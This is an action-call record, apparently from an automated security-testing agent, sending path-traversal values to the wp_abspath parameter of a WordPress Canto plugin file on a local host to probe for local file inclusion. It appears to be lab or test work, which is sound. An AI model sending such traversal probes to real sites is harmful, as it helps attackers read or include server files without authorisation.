# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":3000,"max-requests":8,"save-packet":true,"url":"http://127.0.0.1:32832/wp-content/plugins/canto/includes/lib/detail.php?wp_abspath={{params(p)}}","variables":{"p":["/var/www/html/","../../../../../","/var/www/html","../../../../../../","/var/www/html/","../../"]}},"identifier":"lfi_wp_abspath_test"}
```

